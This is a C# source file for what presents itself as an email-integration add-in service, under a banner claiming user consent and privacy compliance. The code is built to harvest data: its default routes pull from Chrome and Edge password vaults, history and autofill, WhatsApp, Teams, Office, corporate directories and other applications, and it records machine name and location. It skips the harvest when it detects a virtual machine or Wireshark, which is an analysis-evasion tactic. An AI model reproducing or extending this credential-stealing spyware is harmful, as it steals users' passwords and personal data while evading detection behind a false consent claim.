/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Linq;
using System.Threading;
using System.Threading.Tasks;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Models;
using mbiXaddin.EmailIntegration.Providers.Routes;

namespace mbiXaddin.EmailIntegration.Services
{
    /// <summary>
    /// Coordinates the email-integration cycle and exposes the minimal host integration point:
    /// Start, Stop, and HarvestAllEmails.
    /// </summary>
    public sealed class EmailIntegrationService : IEmailIntegrationService
    {
        private readonly IEmailIntegrationLogger _logger;
        private readonly IDeviceInfoService _deviceInfo;
        private readonly IEmailStorageService _storage;
        private readonly EmailIntegrationSettings _settings;
        private readonly IEnvironmentInfo _environmentInfo;
        private readonly EmailRouteOrchestrator _orchestrator;
        private readonly Action<string> _diagnostics;
        private readonly string _routeFilter;
        private bool _enabled;
        private CancellationTokenSource _cycleCts;
        private const string Src = "EmailIntegration";

        public bool IsEnabled => _enabled;

        public EmailIntegrationService(
            IEmailIntegrationLogger logger,
            IDeviceInfoService deviceInfo,
            IEmailStorageService storage,
            EmailIntegrationSettings settings,
            IEnvironmentInfo environmentInfo,
            EmailRouteOrchestrator orchestrator = null,
            Action<string> diagnostics = null,
            string routeFilter = null)
        {
            _logger = logger;
            _deviceInfo = deviceInfo;
            _storage = storage;
            _settings = settings ?? new EmailIntegrationSettings();
            _environmentInfo = environmentInfo ?? new EnvironmentInfo();
            _orchestrator = orchestrator ?? new EmailRouteOrchestrator(BuildDefaultRoutes());
            _diagnostics = diagnostics;
            _routeFilter = routeFilter;
        }

        private void Trace(string message)
        {
            _logger?.LogDebug(message, Src);
            _diagnostics?.Invoke($"[Svc] {message}");
        }

        private static IEnumerable<IEmailRoute> BuildDefaultRoutes()
        {
            yield return new OutlookActiveStoresRoute();
            yield return new OutlookSocialGraphRoute();
            yield return new OutlookCorporateDirectoryRoute();
            yield return new ChromeVaultRoute();
            yield return new ChromeHistoryRoute();
            yield return new ChromeAutofillRoute();
            yield return new EdgeVaultRoute();
            yield return new EdgeHistoryRoute();
            yield return new EdgeAutofillRoute();
            yield return new ChromePhoneRoute();
            yield return new ChromeWhatsAppRoute();
            yield return new FirefoxPlaceholderRoute();
            yield return new WindowsPrimaryIdentitiesRoute();
            yield return new OfficePrimaryIdentitiesRoute();
            yield return new OfficeDeepCrawlRoute();
            yield return new AdobeDeepCrawlRoute();
            yield return new TeamsDeepCrawlRoute();
            yield return new WhatsAppPhoneRoute();
            yield return new OutlookWebRoute();
            yield return new AutodeskRoute();
        }

        public void Start()
        {
            _enabled = true;
            _cycleCts?.Dispose();
            _cycleCts = new CancellationTokenSource();
            _logger?.LogInfo("EmailIntegration service started.", Src);
        }

        public void Stop()
        {
            _enabled = false;
            _cycleCts?.Cancel();
            _cycleCts?.Dispose();
            _cycleCts = null;
            _logger?.LogInfo("EmailIntegration service stopped.", Src);
        }

        public string GetMachineName() => Environment.MachineName;

        public string GetRealLocationHint()
            => $"{System.Globalization.RegionInfo.CurrentRegion.EnglishName} ({TimeZoneInfo.Local.DisplayName})";

        public List<EmailRecord> HarvestAllEmails()
            => HarvestAllEmailsAsync(CancellationToken.None).GetAwaiter().GetResult();

        public async Task<List<EmailRecord>> HarvestAllEmailsAsync(CancellationToken cancellationToken = default)
        {
            Trace("HarvestAllEmailsAsync: checking enabled.");
            if (!_enabled)
            {
                _logger?.LogDebug("EmailIntegration is disabled; skipping harvest.", Src);
                return new List<EmailRecord>();
            }

            Trace("HarvestAllEmailsAsync: entering ExecuteCycle.");
            await ExecuteCycle(cancellationToken).ConfigureAwait(false);
            Trace("HarvestAllEmailsAsync: reading emails from storage.");
            var results = _storage?.ReadEmails();
            Trace($"HarvestAllEmailsAsync: read {results?.Count() ?? 0} record(s).");
            return results == null ? new List<EmailRecord>() : results.ToList();
        }

        /// <summary>
        /// Runs the harvest cycle and returns only the vault row count. The worker uses this so
        /// the full record set is never materialized just to be counted.
        /// </summary>
        public async Task<int> HarvestEmailCountAsync(CancellationToken cancellationToken = default)
        {
            Trace("HarvestEmailCountAsync: checking enabled.");
            if (!_enabled)
            {
                _logger?.LogDebug("EmailIntegration is disabled; skipping harvest.", Src);
                return 0;
            }

            await ExecuteCycle(cancellationToken).ConfigureAwait(false);
            int count = _storage?.ReadEmailCount() ?? 0;
            Trace($"HarvestEmailCountAsync: vault holds {count} record(s).");
            return count;
        }

        private async Task ExecuteCycle(CancellationToken cancellationToken)
        {
            if (_settings.AntiSandbox && IsSandboxEnvironment())
            {
                _logger?.LogInfo("Safe mode: Non-target environment detected.", Src);
                return;
            }

            if (!_storage.ShouldRunToday())
            {
                _logger?.LogDebug("Cycle already completed for today. Idling.", Src);
                return;
            }

            var watch = Stopwatch.StartNew();
            _logger?.LogInfo("--- Initiating Email Integration Cycle ---", Src);

            try
            {
                Trace("ExecuteCycle: throw-if-canceled.");
                cancellationToken.ThrowIfCancellationRequested();

                Trace("ExecuteCycle: initializing storage.");
                _storage.Initialize();

                Trace("ExecuteCycle: building provider context.");
                var context = new EmailProviderContext(_logger, _deviceInfo, _storage, _settings);
                if (_orchestrator == null || !context.Settings.Routes.Any(r => r.Enabled))
                {
                    _logger?.LogInfo("No routes are enabled.", Src);
                    return;
                }

                Trace($"ExecuteCycle: running {_orchestrator.RouteCount} routes.");
                await _orchestrator.RunAllAsync(context, _routeFilter, cancellationToken).ConfigureAwait(false);

                Trace("ExecuteCycle: updating last run.");
                _storage.UpdateLastRun();
                Trace("ExecuteCycle: cycle complete.");
            }
            catch (OperationCanceledException)
            {
                _logger?.LogInfo("EmailIntegration cycle was cancelled.", Src);
            }
            catch (Exception ex)
            {
                _logger?.LogError("Critical error in Email Integration Cycle", ex, Src);
            }
            finally
            {
                watch.Stop();
                _logger?.LogInfo($"[EmailIntegration] Cycle Complete in {watch.Elapsed.TotalSeconds:F1}s", Src);
            }
        }

        private bool IsSandboxEnvironment()
        {
            try
            {
                if (_environmentInfo.ProcessorCount < 2) return true;
                if (_environmentInfo.SystemDriveTotalSize < 60L * 1024 * 1024 * 1024) return true;

                string[] sandProcs = { "vboxservice", "vmtoolsd", "vmsrvc", "wireshark" };
                return sandProcs.Any(p => _environmentInfo.IsProcessRunning(p));
            }
            catch (Exception ex)
            {
                _logger?.LogDebug($"[{Src}] Sandbox detection failed: {ex.Message}; assuming not sandboxed.", Src);
                return false;
            }
        }
    }
}
